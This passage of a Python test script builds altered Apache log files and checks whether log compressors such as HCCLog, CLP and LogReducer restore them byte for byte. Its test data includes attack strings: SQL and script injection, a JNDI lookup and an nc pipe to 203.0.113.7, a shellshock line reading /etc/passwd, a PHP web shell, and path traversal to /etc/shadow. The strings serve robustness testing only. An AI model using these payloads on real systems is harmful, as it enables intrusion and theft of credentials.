#!/usr/bin/env python3
"""Fidelity test: which tools give a file back byte for byte when it is not a well-formed log?

usage:
  fidelity.py [--base data/ds2_apache_logs.txt] [--out results/paper-2026-12] [--tools DIR] [--tmp DIR]
              [--only TOOL,...] [--cases ID,...] [--lock FILE] [--timeout SECONDS] [--resume FILE]
  fidelity.py --write-corpus DIR [--base FILE]     write the test files (DIR/<id>.log) and their list, run nothing
  fidelity.py --list                                show the test files and the tools

The corpus. Every test file isolates one property that occurs in real logs or that an attacker can cause. All
files are derived from the first 2000 lines of --base (DS-2 of the article), so that a tool that learns templates
has realistic material to learn from. Unless the property concerns the whole file, it is given to every 40th
line (lines 40, 80, ..., 2000: 50 lines) and the other 1950 lines stay as they are. The construction uses no
random numbers except a SHA-256 counter stream, so the same --base gives the same files, bit for bit, on every
machine and Python version; the size, the number of lines and the SHA-256 of each file are in the results.
The files fall into the five groups of the article (line structure, spacing, numbers and times, bytes, content)
plus the unmodified 2000 lines as a control; "property" says what a file tests. Files marked "post hoc" were
added after we had read the source of the tools under test or probed them; the others were fixed beforehand.
The summary counts with and without the marked files.

The tools, each through its command line exactly as in logtools.py (whose find_tools() and roundtrip() are used):
  hcclog          HCCLog, default settings                    hcclog.py compress / decompress
  hcclog-pieces   HCCLog, pieces of 64 KiB, two processes     ... --chunk-mb 0.0625 --jobs 2
  hcclog-xz       HCCLog with the xz back-end                 ... --backend xz --level 6
  clp             CLP, default level, no schema file          clp c / clp x
  logreducer      LogReducer, the three commands of its README with default settings; the training sample is
                  drawn after random.seed(1) so that the run can be repeated
  gzip, xz, zstd  the command-line programs at their default levels, as controls

Outcome of a tool on a file:
  exact          the restored file is identical to the input (SHA-256)
  differs        a file is restored that is not identical; the result says how many lines differ, in which way
                 (the classes of logtools.difference()), where the first difference is, and which of these
                 kinds of difference do not already occur on the unmodified file ("beyond_unmodified")
  refused        the tool stops with an error during training or compression; no usable archive exists. The
                 end of the tool's message is kept (with short names for the paths of this machine, see
                 logtools.py), and the number of bytes it left in its archive directory.
  unrestorable   compression reported success, but restoration fails or restores no file
  crash          a command of the tool was killed by a signal (the signal number is kept)
  hang           a command was stopped at the time limit (--timeout, default 600 s)
Whatever a tool does with the empty file and the other degenerate inputs is reported as it happens. A tool that
could not even be started (--tmp has no room, or a path that LogReducer cannot handle) has no outcome: the script
stops and says why.

Output in --out:
  fidelity.json   "meta" (machine, tool versions, base file with size and SHA-256), "cases", "tools",
                  "outcomes" (one entry per file and tool, with the details above) and "summary" (counts per
                  tool and group)
  fidelity.txt    the matrix, files as rows and tools as columns, then one line per cell that is not "exact"
With --only or --cases the results go to fidelity-partial.json / .txt instead, so that a partial run never
replaces the full result.

LogReducer's block encoder holds 1.7 to 1.8 GB of memory whatever the input. --lock FILE takes an exclusive flock
on FILE around each of its runs (see logtools.py); the other tools need a few tens of MiB and take no lock. No
times are recorded here. Where such a lock is shared the test can take long: with --resume FILE every finished
cell is noted in FILE, and a run that was interrupted continues where it stopped.

A result other than "exact" for one of the HCCLog columns is a defect of HCCLog: the script says so at the end
and exits with status 2. Exit status 3: a tool is not installed (logtools.py --install).
"""
import argparse, calendar, hashlib, json, os, re, shutil, sys, time

sys.dont_write_bytecode = True               # importing logtools must not leave a __pycache__ in the repository
HERE = os.path.dirname(os.path.abspath(__file__))
sys.path.insert(0, HERE)
import logtools

BASE = os.path.join(HERE, 'data', 'ds2_apache_logs.txt')
OUT = os.path.join(HERE, 'results', 'paper-2026-12')
BASE_LINES = 2000
STEP = 40                                    # the property goes to lines 40, 80, ...

TOOLS = [  # column, job of logtools.py, what it is
    ('hcclog', 'hcclog3', 'cli', 'HCCLog, default settings'),
    ('hcclog-pieces', 'hcclog3', 'cli/c0.0625/j2', 'HCCLog, pieces of 64 KiB, two processes'),
    ('hcclog-xz', 'hcclog3', 'xz:6', 'HCCLog, xz back-end'),
    ('clp', 'clp', 'default', 'CLP, default level, built-in heuristics (no schema file)'),
    ('logreducer', 'logreducer', 'default/seed1', 'LogReducer, default settings, training sample drawn with seed 1'),
    ('gzip', 'gzip-cli', '6', 'gzip -6 (control)'),
    ('xz', 'xz-cli', '6', 'xz -6 (control)'),
    ('zstd', 'zstd-cli', '3', 'zstd -3 (control)'),
]
OURS = ('hcclog', 'hcclog-pieces', 'hcclog-xz')
GROUPS = ('control', 'line structure', 'spacing', 'numbers and times', 'bytes', 'content')

# ------------------------------------------------------------------------------------------------- building blocks

CLF = re.compile(rb'(\S+) (\S+) (\S+) \[(\d\d)/(\w{3})/(\d{4}):(\d\d):(\d\d):(\d\d) ([+-]\d{4})\] '
                 rb'"([^"]*)" (\d{3}) (\S+) "([^"]*)" "([^"]*)"$')
HOST, IDENT, USER, DAY, MON, YEAR, HH, MM, SS, ZONE, REQ, STATUS, SIZE, REF, AGENT = range(15)
MONTHS = (b'Jan', b'Feb', b'Mar', b'Apr', b'May', b'Jun', b'Jul', b'Aug', b'Sep', b'Oct', b'Nov', b'Dec')
QUOTES = (b'"',) * 6


def fields(line):
    m = CLF.match(line)
    if not m:
        raise SystemExit('the base file has a line that is not in combined log format: %r' % line[:80])
    return list(m.groups())


def build(f, q=QUOTES):
    """The line of these fields; q are the six quotation marks around request, referrer and user agent."""
    return (b'%s %s %s [%s/%s/%s:%s:%s:%s %s] ' % tuple(f[:REQ])
            + q[0] + f[REQ] + q[1] + b' ' + f[STATUS] + b' ' + f[SIZE] + b' ' + q[2] + f[REF] + q[3] + b' ' + q[4] + f[AGENT] + q[5])


def edited(L, change):
    """A copy of the lines L in which change(k, fields) has rewritten every STEP-th line (k counts them from 0).
    change alters the fields in place, or returns the new line."""
    out = list(L)
    for k, i in enumerate(range(STEP - 1, len(L), STEP)):
        f = fields(L[i])
        line = change(k, f)
        out[i] = build(f) if line is None else line
    return out


def text(lines):
    return b''.join(l + b'\n' for l in lines)


def mid(x, ins):
    """x with ins put into its middle."""
    return x[:len(x) // 2] + ins + x[len(x) // 2:]


def url_edit(req, fn):
    """The request line with fn applied to its URL (its second word; the last one if it has no three words)."""
    p = req.split(b' ')
    k = 1 if len(p) == 3 else len(p) - 1
    p[k] = fn(p[k])
    return b' '.join(p)


def sprinkle(L, words, where=(REQ, REF, AGENT)):
    """Every STEP-th line gets one of the words: into its URL, its referrer or its user agent, in turn."""
    def change(k, f):
        w, field = words[k % len(words)], where[k % len(where)]
        if field == REQ:
            f[REQ] = url_edit(f[REQ], lambda u: b'/' + w + u)
        elif field == REF:
            f[REF] = (b'http://example.org/' if f[REF] == b'-' else f[REF] + b'?q=') + w
        else:
            f[AGENT] = f[AGENT] + b' ' + w
    return text(edited(L, change))


def in_turn(L, ins):
    """Every STEP-th line gets ins(k) into the middle of its URL, its referrer or its user agent, in turn."""
    def change(k, f):
        if k % 3 == 0:
            f[REQ] = url_edit(f[REQ], lambda u: mid(u, ins(k)))
        else:
            field = (REF, AGENT)[k % 3 - 1]
            f[field] = mid(f[field], ins(k))
    return text(edited(L, change))


class Rand:
    """Reproducible pseudo-random bytes, the same on every machine and Python version: SHA-256 of a name and a
    counter."""

    def __init__(self, name):
        self.name, self.n, self.buf = name.encode(), 0, b''

    def bytes(self, k):
        while len(self.buf) < k:
            self.buf += hashlib.sha256(self.name + b'/%d' % self.n).digest()
            self.n += 1
        out, self.buf = self.buf[:k], self.buf[k:]
        return out

    def below(self, n):
        return int.from_bytes(self.bytes(8), 'big') % n

    def without(self, k, banned):
        """k bytes, none of them in banned."""
        out = b''
        while len(out) < k:
            out += self.bytes(k - len(out)).translate(None, banned)
        return out


def epoch(f):
    """Seconds since 1970 of the time stamp of a line (the base file is in UTC throughout)."""
    return calendar.timegm((int(f[YEAR]), MONTHS.index(f[MON]) + 1, int(f[DAY]), int(f[HH]), int(f[MM]), int(f[SS])))


# ---------------------------------------------------------------------------------------------------- the test files

CASES = []


def case(cid, group, prop, what, post_hoc=False):
    """Register a test file: make(L) returns its bytes from the lines L of the base (without line ends)."""
    def add(make):
        CASES.append({'id': cid, 'group': group, 'property': prop, 'what': what, 'post_hoc': post_hoc, 'make': make})
        return make
    return add


@case('unmodified', 'control', 'none', 'the first 2000 lines of the base file, unchanged')
def _(L):
    return text(L)


# line structure
@case('crlf', 'line structure', 'carriage returns', 'every line ends with CR LF')
def _(L):
    return b''.join(l + b'\r\n' for l in L)


@case('mixed-endings', 'line structure', 'mixed endings', 'every third line ends with CR LF, the others with LF')
def _(L):
    return b''.join(l + (b'\r\n' if i % 3 == 2 else b'\n') for i, l in enumerate(L))


@case('cr-inside', 'line structure', 'carriage returns',
      'a carriage return inside the URL, the referrer or the user agent of 50 lines')
def _(L):
    return in_turn(L, lambda k: b'\r')


@case('cr-only', 'line structure', 'carriage returns', 'every line ends with CR alone; the file contains no LF')
def _(L):
    return b''.join(l + b'\r' for l in L)


@case('no-final-lf', 'line structure', 'missing final line feed', 'the last line is not terminated')
def _(L):
    return b'\n'.join(L)


@case('empty-lines', 'line structure', 'empty lines',
      '102 empty lines: one before the first line, one to three after every 40th line and so at the end')
def _(L):
    out = [b'']
    for i, l in enumerate(L):
        out.append(l)
        if (i + 1) % STEP == 0:
            out += [b''] * ((i + 1) // STEP % 3 + 1)
    return text(out)


@case('bom', 'line structure', 'byte-order mark', 'a UTF-8 byte-order mark (EF BB BF) before the first line')
def _(L):
    return b'\xef\xbb\xbf' + text(L)


# spacing
@case('space-doubled', 'spacing', 'doubled blanks', 'one blank doubled in 50 lines, at a place that varies')
def _(L):
    def change(k, f):
        p = build(f).split(b' ')
        j = 1 + k * 3 % (len(p) - 1)
        return b' '.join(p[:j]) + b'  ' + b' '.join(p[j:])
    return text(edited(L, change))


@case('space-leading', 'spacing', 'leading blanks', '50 lines begin with one to four blanks')
def _(L):
    return text(edited(L, lambda k, f: b' ' * (k % 4 + 1) + build(f)))


@case('space-trailing', 'spacing', 'trailing blanks', '50 lines end with one to four blanks')
def _(L):
    return text(edited(L, lambda k, f: build(f) + b' ' * (k % 4 + 1)))


@case('space-only-lines', 'spacing', 'lines of blanks only',
      '50 added lines that consist of blanks and tab characters only')
def _(L):
    out = []
    for i, l in enumerate(L):
        out.append(l)
        if (i + 1) % STEP == 0:
            out.append((b' ', b'  ', b'\t', b' \t ', b'    ')[(i + 1) // STEP % 5])
    return text(out)


@case('tab-separators', 'spacing', 'tab characters', 'tab characters instead of blanks between the fields of 50 lines')
def _(L):
    def change(k, f):
        return b'\t'.join((f[HOST], f[IDENT], f[USER], b'[%s/%s/%s:%s:%s:%s %s]' % tuple(f[DAY:REQ]), b'"' + f[REQ] + b'"',
                           f[STATUS], f[SIZE], b'"' + f[REF] + b'"', b'"' + f[AGENT] + b'"'))
    return text(edited(L, change))


@case('tab-inside', 'spacing', 'tab characters', 'a tab character inside the URL, the referrer or the user agent of 50 lines')
def _(L):
    return in_turn(L, lambda k: b'\t')


# numbers and times
@case('zeros-number', 'numbers and times', 'leading zeros',
      'leading zeros in the response size or the status of 50 lines ("0200", "00012345", "000")')
def _(L):
    def change(k, f):
        if k % 3 == 0:
            f[SIZE] = b'0' * (k % 5 + 1) + (f[SIZE] if f[SIZE].isdigit() else b'0')
        elif k % 3 == 1:
            f[STATUS] = b'0' + f[STATUS]
        else:
            f[SIZE] = b'000'
    return text(edited(L, change))


@case('zeros-host', 'numbers and times', 'leading zeros',
      'the client address of 50 lines written with three digits per part ("083.149.009.216")')
def _(L):
    def change(k, f):
        f[HOST] = b'.'.join(p.zfill(3) for p in f[HOST].split(b'.'))
    return text(edited(L, change))


@case('num-beyond-32-bits', 'numbers and times', 'numbers beyond 32 bits',
      'response sizes from 2^31 - 1 to 2^63 - 1 in 50 lines')
def _(L):
    sizes = (2 ** 31 - 1, 2 ** 31, 2 ** 32 - 1, 2 ** 32, 2 ** 32 + 1, 2 ** 40, 2 ** 53 + 1, 2 ** 63 - 1)

    def change(k, f):
        f[SIZE] = b'%d' % sizes[k % len(sizes)]
    return text(edited(L, change))


@case('num-beyond-64-bits', 'numbers and times', 'numbers beyond 64 bits',
      'response sizes from 2^63 to a number of 40 digits in 50 lines')
def _(L):
    sizes = (2 ** 63, 2 ** 64 - 1, 2 ** 64, 2 ** 64 + 1, 10 ** 20, 10 ** 30 + 7, 2 ** 128, int('9' * 40))

    def change(k, f):
        f[SIZE] = b'%d' % sizes[k % len(sizes)]
    return text(edited(L, change))


@case('date-impossible', 'numbers and times', 'impossible dates',
      'days that do not exist in 50 lines (30/Feb, 31/Apr, 29/Feb/2015, 00/May, 32/Jan, 99/Dec)')
def _(L):
    days = ((b'30', b'Feb'), (b'31', b'Apr'), (b'29', b'Feb'), (b'00', b'May'), (b'32', b'Jan'), (b'31', b'Jun'),
            (b'99', b'Dec'), (b'31', b'Sep'), (b'31', b'Nov'))

    def change(k, f):
        f[DAY], f[MON] = days[k % len(days)]
    return text(edited(L, change))


@case('time-impossible', 'numbers and times', 'impossible times',
      'times of day that do not exist in 50 lines (24:00:00, 23:60:00, 23:59:61, 25:61:61, 99:99:99)')
def _(L):
    times = ((b'24', b'00', b'00'), (b'23', b'60', b'00'), (b'23', b'59', b'61'), (b'25', b'61', b'61'),
             (b'99', b'99', b'99'), (b'24', b'60', b'60'))

    def change(k, f):
        f[HH], f[MM], f[SS] = times[k % len(times)]
    return text(edited(L, change))


@case('time-leap-second', 'numbers and times', 'leap second',
      '50 lines carry the leap second of 2015, [30/Jun/2015:23:59:60 +0000]', post_hoc=True)
def _(L):
    def change(k, f):
        f[DAY:ZONE] = b'30', b'Jun', b'2015', b'23', b'59', b'60'
    return text(edited(L, change))


@case('date-sentinel', 'numbers and times', 'dates far from the present',
      'dates that software writes when it has no time, in 50 lines (01/Jan/0001, 01/Jan/1601, 01/Jan/1970, '
      '19/Jan/2038, 31/Dec/9999)', post_hoc=True)
def _(L):
    dates = ((b'01', b'Jan', b'0001', b'00', b'00', b'00'), (b'01', b'Jan', b'1601', b'00', b'00', b'00'),
             (b'01', b'Jan', b'1970', b'00', b'00', b'00'), (b'19', b'Jan', b'2038', b'03', b'14', b'08'),
             (b'31', b'Dec', b'9999', b'23', b'59', b'59'))

    def change(k, f):
        f[DAY:ZONE] = dates[k % len(dates)]
    return text(edited(L, change))


@case('tz-unusual', 'numbers and times', 'unusual time zones',
      'time zones off the full hour and at the ends of the range in 50 lines (+0545, +1245, +1400, -1200, -0930)')
def _(L):
    zones = (b'+0545', b'+1245', b'+1400', b'-1200', b'-0930', b'+0530', b'+0845', b'-0230')

    def change(k, f):
        f[ZONE] = zones[k % len(zones)]
    return text(edited(L, change))


@case('order-reversed', 'numbers and times', 'entries out of order', 'the 2000 lines in reverse order')
def _(L):
    return text(L[::-1])


@case('order-shuffled', 'numbers and times', 'entries out of order', 'the 2000 lines in pseudo-random order')
def _(L):
    out, r = list(L), Rand('order-shuffled')
    for i in range(len(out) - 1, 0, -1):
        j = r.below(i + 1)
        out[i], out[j] = out[j], out[i]
    return text(out)


# bytes
LATIN1 = (b'caf\xe9', b'cr\xe8me-br\xfbl\xe9e', b'stra\xdfe', b'm\xfcnchen', b'espa\xf1a', b'gar\xe7on', b'\xe5ngstr\xf6m',
          b'na\xefve', b'\xa9\xae\xb1\xbc', b'\xa0\xff')
UTF8 = tuple(w.encode('utf-8') for w in (
    'caf\u00e9', 'cr\u00e8me-br\u00fbl\u00e9e', 'stra\u00dfe', 'ti\u1ebfng-Vi\u1ec7t', '\u65e5\u672c\u8a9e',
    '\u0440\u0443\u0441\u0441\u043a\u0438\u0439', '\u03b5\u03bb\u03bb\u03b7\u03bd\u03b9\u03ba\u03ac',
    '\u0639\u0631\u0628\u0649', '\U0001f600\U0001f680', 'e\u0301'))
BAD_UTF8 = tuple(b'bad' + s + b'end' for s in (
    b'\xc3', b'\x80', b'\xc0\xaf', b'\xed\xa0\x80', b'\xf5\x80\x80\x80', b'\xfe\xff', b'\xe2\x82', b'\xf0\x9f\x98',
    b'\xc3\x28', b'\xff'))


@case('latin1', 'bytes', 'ISO-8859-1 text', 'words in ISO-8859-1 (bytes A0 to FF) in the URL, referrer or user agent of 50 lines')
def _(L):
    return sprinkle(L, LATIN1)


@case('latin1-first-line', 'bytes', 'ISO-8859-1 text', 'one word in ISO-8859-1 ("caf\\xe9") in the URL of the first line',
      post_hoc=True)
def _(L):
    f = fields(L[0])
    f[REQ] = url_edit(f[REQ], lambda u: b'/' + LATIN1[0] + u)
    return text([build(f)] + L[1:])


@case('utf8-text', 'bytes', 'valid UTF-8 text',
      'words in valid UTF-8 of two to four bytes per character in the URL, referrer or user agent of 50 lines')
def _(L):
    return sprinkle(L, UTF8)


@case('utf8-split-4096', 'bytes', 'valid UTF-8 text',
      'one valid two-byte UTF-8 character (U+00E9) whose bytes are the 4096th and the 4097th of the file', post_hoc=True)
def _(L):
    t = text(L)
    return t[:4095] + b'\xc3\xa9' + t[4095:]


@case('utf8-invalid', 'bytes', 'invalid UTF-8',
      'invalid UTF-8 (lone and missing continuation bytes, overlong forms, surrogates, FE, FF) in 50 lines')
def _(L):
    return sprinkle(L, BAD_UTF8)


@case('nul', 'bytes', 'NUL bytes', 'one or three NUL bytes inside the URL, the referrer or the user agent of 50 lines')
def _(L):
    return in_turn(L, lambda k: b'\0' * (1 if k % 2 else 3))


@case('binary-lines', 'bytes', 'binary data',
      'the request of 50 lines replaced by 24 to 64 pseudo-random bytes (any value but LF, CR and the quotation mark)')
def _(L):
    r = Rand('binary-lines')

    def change(k, f):
        f[REQ] = r.without(24 + k * 7 % 41, b'\n\r"')
    return text(edited(L, change))


@case('binary-file', 'bytes', 'binary data',
      '2000 lines of 16 to 271 pseudo-random bytes each (any value but LF): nothing in the file is text')
def _(L):
    r = Rand('binary-file')
    return text([r.without(16 + r.below(256), b'\n') for _ in L])


@case('long-line', 'bytes', 'a line of one megabyte',
      'line 1001 has a query string of letters and digits that makes it 1,048,576 bytes long')
def _(L):
    f = fields(L[1000])
    room = (1 << 20) - 1 - len(build(f)) - len(b'?data=')
    alnum = b'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789'
    fill = Rand('long-line').bytes(room).translate(bytes(alnum[b % 62] for b in range(256)))
    f[REQ] = url_edit(f[REQ], lambda u: u + b'?data=' + fill)
    return text(L[:1000] + [build(f)] + L[1001:])


# content
@case('quote-unbalanced', 'content', 'unbalanced quotes',
      'a quotation mark missing or one too many in 50 lines (request, referrer or user agent)')
def _(L):
    def change(k, f):
        q = list(QUOTES)
        if k % 4 == 1:
            f[REQ] = url_edit(f[REQ], lambda u: mid(u, b'"'))
        else:
            q[(1, 0, 5, 2)[k % 4]] = b''        # request not closed / user agent not closed / referrer not opened
        return build(f, q)
    return text(edited(L, change))


@case('quote-escaped', 'content', 'escaped quotes',
      'quotation marks and backslashes escaped with a backslash, as Apache writes them, in 50 lines')
def _(L):
    def change(k, f):
        if k % 3 == 0:
            f[AGENT] = mid(f[AGENT], b' \\"quoted\\" ')
        elif k % 3 == 1:
            f[REF] = (b'http://example.org/' if f[REF] == b'-' else f[REF]) + b'?q=\\"a\\"&dir=C:\\\\temp\\\\'
        else:
            f[REQ] = url_edit(f[REQ], lambda u: u + b'?name=\\"x\\"')
    return text(edited(L, change))


INJECT = (b"' OR '1'='1' --", b'1;DROP TABLE users;--', b'<script>alert(document.cookie)</script>',
          b'${jndi:ldap://203.0.113.7:1389/a}', b"() { :;}; /bin/bash -c 'cat /etc/passwd'",
          b'`id`;$(uname -a)|nc 203.0.113.7 4444', b'%n%n%s%s%x%x', b'%0d%0aSet-Cookie:%20sid=1',
          b'{{7*7}}<%= 7*7 %>#{7*7}', b"<?php system($_GET['c']); ?>", b'\\x1b[2J\\x1b[31mFAKE\\x1b[0m',
          b'127.0.0.1 - - [01/Jan/2026:00:00:00 +0000] \\"GET /forged HTTP/1.1\\" 200 1')
TRAVERSAL = (b'../../../../etc/passwd', b'..%2f..%2f..%2f..%2fetc%2fshadow', b'....//....//....//etc/passwd',
             b'%2e%2e/%2e%2e/%2e%2e/boot.ini', b'..\\..\\..\\windows\\win.ini', b'cgi-bin/.%2e/.%2e/.%2e/.%2e/bin/sh',
             b'%c0%ae%c0%ae/%c0%ae%c0%ae/etc/passwd', b'static/..;/..;/admin', b'..%252f..%252f..%252fetc%252fpasswd',
             b'./././../.././../proc/self/environ')


@case('inject', 'content', 'injection strings',
      'injection strings (SQL, script, shell, JNDI, format string, header, forged log line) in 50 lines')
def _(L):
    return sprinkle(L, INJECT)


@case('traversal', 'content', 'traversal strings', 'path traversal strings in the URL of 50 lines')
def _(L):
    def change(k, f):
        w = TRAVERSAL[k % len(TRAVERSAL)]
        f[REQ] = url_edit(f[REQ], (lambda u: b'/' + w) if k % 2 else (lambda u: u + b'?file=' + w))
    return text(edited(L, change))


@case('format-json', 'content', 'files without any valid line',
      'the same 2000 requests as JSON objects, one per line (a JSON access log)')
def _(L):
    out = []
    for l in L:
        f = [x.replace(b'\\', b'\\\\') for x in fields(l)]
        out.append(b'{"time":"%s-%02d-%sT%s:%s:%s%s:%s","remote_addr":"%s","request":"%s","status":%s,'
                   b'"body_bytes_sent":%s,"http_referer":"%s","http_user_agent":"%s"}'
                   % (f[YEAR], MONTHS.index(f[MON]) + 1, f[DAY], f[HH], f[MM], f[SS], f[ZONE][:3], f[ZONE][3:], f[HOST],
                      f[REQ], f[STATUS], f[SIZE] if f[SIZE].isdigit() else b'0', f[REF], f[AGENT]))
    return text(out)


@case('format-squid', 'content', 'files without any valid line',
      'the same 2000 requests in the native format of the Squid proxy (time as seconds.milliseconds first)')
def _(L):
    out = []
    for i, l in enumerate(L):
        f = fields(l)
        p = f[REQ].split(b' ')
        out.append(b'%d.%03d %6d %s TCP_MISS/%s %s %s http://www.example.org%s - DIRECT/192.0.2.%d -'
                   % (epoch(f), i * 37 % 1000, i * 7 % 900, f[HOST], f[STATUS], f[SIZE] if f[SIZE].isdigit() else b'0',
                      p[0], p[1], i % 250 + 1))
    return text(out)


@case('format-msec', 'content', 'files without any valid line',
      'the same 2000 requests in a custom Apache format that begins with %{msec}t, the time in milliseconds '
      'since 1970 as one integer', post_hoc=True)
def _(L):
    out = []
    for i, l in enumerate(L):
        f = fields(l)
        out.append(b'%d%03d %s %s %s "%s"' % (epoch(f), i * 37 % 1000, f[HOST], f[STATUS], f[SIZE], f[REQ]))
    return text(out)


@case('text-prose', 'content', 'files without any valid line',
      '2000 lines of 4 to 15 words each, drawn from the words of the user agents: plain text, no fields')
def _(L):
    words = sorted(set(w for l in L for w in re.findall(rb'[A-Za-z]{3,}', fields(l)[AGENT])))
    r = Rand('text-prose')
    return text([b' '.join(words[r.below(len(words))] for _ in range(4 + r.below(12))) + b'.' for _ in L])


@case('only-empty-lines', 'content', 'files without any valid line', '2000 line feeds and nothing else')
def _(L):
    return b'\n' * len(L)


@case('empty', 'content', 'the empty file', 'a file of 0 bytes')
def _(L):
    return b''


@case('one-lf', 'content', 'degenerate files', 'a file of one byte, a line feed')
def _(L):
    return b'\n'


@case('one-line', 'content', 'degenerate files', 'the first line of the base file alone')
def _(L):
    return L[0] + b'\n'


def corpus(base):
    """[(case, bytes of its file)] for the base file; each case gets its size, line count and SHA-256."""
    with open(base, 'rb') as f:
        L = []
        for line in f:
            if len(L) == BASE_LINES:
                break
            L.append(line.rstrip(b'\n'))
    if len(L) < BASE_LINES:
        raise SystemExit('%s has fewer than %d lines' % (base, BASE_LINES))
    made = []
    for c in CASES:
        data = c['make'](list(L))
        info = {k: v for k, v in c.items() if k != 'make'}
        info.update(file=c['id'] + '.log', size=len(data), lines=data.count(b'\n') + (not data.endswith(b'\n') and data != b''),
                    sha256=hashlib.sha256(data).hexdigest())
        made.append((info, data))
    return made, hashlib.sha256(text(L)).hexdigest()


def write_corpus(made, directory):
    os.makedirs(directory, exist_ok=True)
    for info, data in made:
        with open(os.path.join(directory, info['file']), 'wb') as f:
            f.write(data)


# ------------------------------------------------------------------------------------------------------ running it

def left_behind(path):
    """Bytes a tool left where its archive should be."""
    if not path or not os.path.exists(path):
        return 0
    return os.path.getsize(path) if os.path.isfile(path) else sum(s for _, s in logtools.files(path))


def verdict(e):
    """The outcome of one round trip (a result line of logtools.roundtrip) and its details."""
    d = {}
    if e.get('ok') is True:
        return 'exact', d
    if e.get('ok') is False:
        for k in ('restored_size', 'src_lines', 'restored_lines', 'diff_lines', 'lines_changed', 'lines_missing',
                  'lines_added', 'first_diff_line', 'diff_classes', 'diff_examples', 'diff_note'):
            d[k] = e[k]
        return 'differs', d
    phase, rc, msg = e.get('error_phase'), e.get('error_rc'), e.get('error', '')
    d.update(phase=phase, exit_status=rc, message=msg, archive_bytes_left=left_behind(e['paths']['archive']))
    if 'time limit' in msg:
        return 'hang', d
    if rc is not None and rc < 0:
        return 'crash', d
    if phase in ('train', 'comp'):
        return 'refused', d
    return 'unrestorable', d


def kinds(d):
    """The single kinds of difference in a 'differs' result ("a + b" names two)."""
    return set(k for label in d.get('diff_classes', {}) for k in label.split(' + '))


def one_line(o):
    """A cell that is not 'exact', in one line."""
    if o['outcome'] == 'differs':
        s = '%d of %d lines differ' % (o['diff_lines'], o['src_lines'])
        if o['lines_added']:
            s += ', %d lines added' % o['lines_added']
        s += ' (restored %d B); first in line %s; ' % (o['restored_size'], o['first_diff_line'])
        s += '; '.join('%d x %s' % (n, k) for k, n in sorted(o['diff_classes'].items(), key=lambda kv: (-kv[1], kv[0])))
        if 'beyond_unmodified' in o:
            s += (' | not seen on the unmodified file: ' + ', '.join(o['beyond_unmodified'])) if o['beyond_unmodified'] \
                else ' | the same kinds of difference as on the unmodified file'
        return s
    msg = ' '.join(o['message'].split())
    return '%s step, exit status %s, %d B left in the archive directory: %s' % (o['phase'], o['exit_status'],
                                                                              o['archive_bytes_left'], msg[-260:])


def main():
    ap = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument('--base', default=BASE, help='log file whose first 2000 lines the corpus is built from (default: %(default)s)')
    ap.add_argument('--out', default=OUT, help='directory for fidelity.json and fidelity.txt (default: %(default)s)')
    ap.add_argument('--tools', default=logtools.TOOLS, help='where CLP and LogReducer are installed')
    ap.add_argument('--tmp', default=os.path.join(HERE, 'run', 'fidelity_work'),
                    help='scratch directory on a real disk, without spaces in its path (default: %(default)s)')
    ap.add_argument('--only', default='', help='run only these tools (comma-separated column names)')
    ap.add_argument('--cases', default='', help='run only these test files (comma-separated identifiers)')
    ap.add_argument('--lock', default=None, metavar='FILE', help='hold an exclusive flock on FILE while LogReducer runs')
    ap.add_argument('--timeout', type=float, default=600, help='stop a command after this many seconds (default: %(default)s)')
    ap.add_argument('--resume', metavar='FILE', help='note every finished cell in FILE and take the cells it already holds '
                                                     'from there (same file, same job, same tool version)')
    ap.add_argument('--write-corpus', metavar='DIR', help='write the test files to DIR and exit')
    ap.add_argument('--list', action='store_true', help='show the test files and the tools, and exit')
    a = ap.parse_args()
    made, base_sha = corpus(a.base)
    if a.list or a.write_corpus:
        if a.write_corpus:
            write_corpus(made, a.write_corpus)
        for info, _ in made:
            print('%-20s %-18s %9d B %5d lines  %s%s' % (info['id'], info['group'], info['size'], info['lines'],
                                                       info['what'], '  [post hoc]' if info['post_hoc'] else ''))
        print('%d files%s' % (len(made), ' written to ' + a.write_corpus if a.write_corpus else ''))
        if a.list:
            for col, tool, param, what in TOOLS:
                print('%-14s %s=%s  %s' % (col, tool, param, what))
        return 0
    wanted = [t for t in TOOLS if not a.only or t[0] in a.only.split(',')]
    chosen = [m for m in made if not a.cases or m[0]['id'] in a.cases.split(',')]
    if not wanted or not chosen:
        ap.error('--only / --cases name no known tool or test file')
    found = logtools.find_tools(a.tools)
    missing = sorted(set(t[1] for t in wanted) - set(found))
    if missing:
        for n in missing:
            print(logtools.how_to_install(n, a.tools))
        return 3
    partial = len(wanted) < len(TOOLS) or len(chosen) < len(made)
    kept = {}                                       # finished cells of an earlier, interrupted run
    if a.resume and os.path.exists(a.resume):
        with open(a.resume) as f:
            for line in f:
                c = json.loads(line)
                kept[c['sha256'], c['job'], c['version']] = c['result']
    tmp = logtools.scratch(os.path.abspath(a.tmp))
    outcomes = {}
    try:
        files_dir = os.path.join(tmp, 'corpus')
        write_corpus(chosen, files_dir)
        for col, tool, param, _ in wanted:
            for info, _ in chosen:
                key = (info['sha256'], '%s=%s' % (tool, param), found[tool])
                if key in kept:
                    o, note = kept[key], '  (from %s)' % os.path.basename(a.resume)
                else:
                    src, work = os.path.join(files_dir, info['file']), os.path.join(tmp, 'work')
                    with logtools.Lock(a.lock if tool == 'logreducer' else None):
                        e = logtools.roundtrip(tool, param, src, work, a.tools, a.timeout, 0, info['sha256'], 'default')
                        if 'error' in e and not e['cmds']:
                            raise SystemExit('%s was not run on %s: %s' % (col, info['id'], e['error']))
                        what, d = verdict(e)        # looks at what the tool left behind: before the directory goes
                    shutil.rmtree(work, ignore_errors=True)
                    o, note = dict(d, outcome=what), ''
                    if a.resume:
                        with open(a.resume, 'a') as f:
                            f.write(json.dumps({'sha256': key[0], 'job': key[1], 'version': key[2], 'result': o},
                                               sort_keys=True) + '\n')
                outcomes[info['id'], col] = dict(o, case=info['id'], tool=col)
                print('%-20s %-14s %s%s' % (info['id'], col, o['outcome'], note), flush=True)
    finally:
        shutil.rmtree(tmp, ignore_errors=True)
    for (cid, col), o in outcomes.items():          # which kinds of difference are due to the property?
        ref = outcomes.get(('unmodified', col))
        if o['outcome'] == 'differs' and cid != 'unmodified' and ref is not None:
            o['beyond_unmodified'] = sorted(kinds(o) - kinds(ref))
    cols = [t[0] for t in wanted]
    summary = {}
    for col in cols:
        per = summary[col] = {}
        for g in GROUPS + ('all', 'all but control', 'all but control and post hoc'):
            n = {}
            for info, _ in chosen:
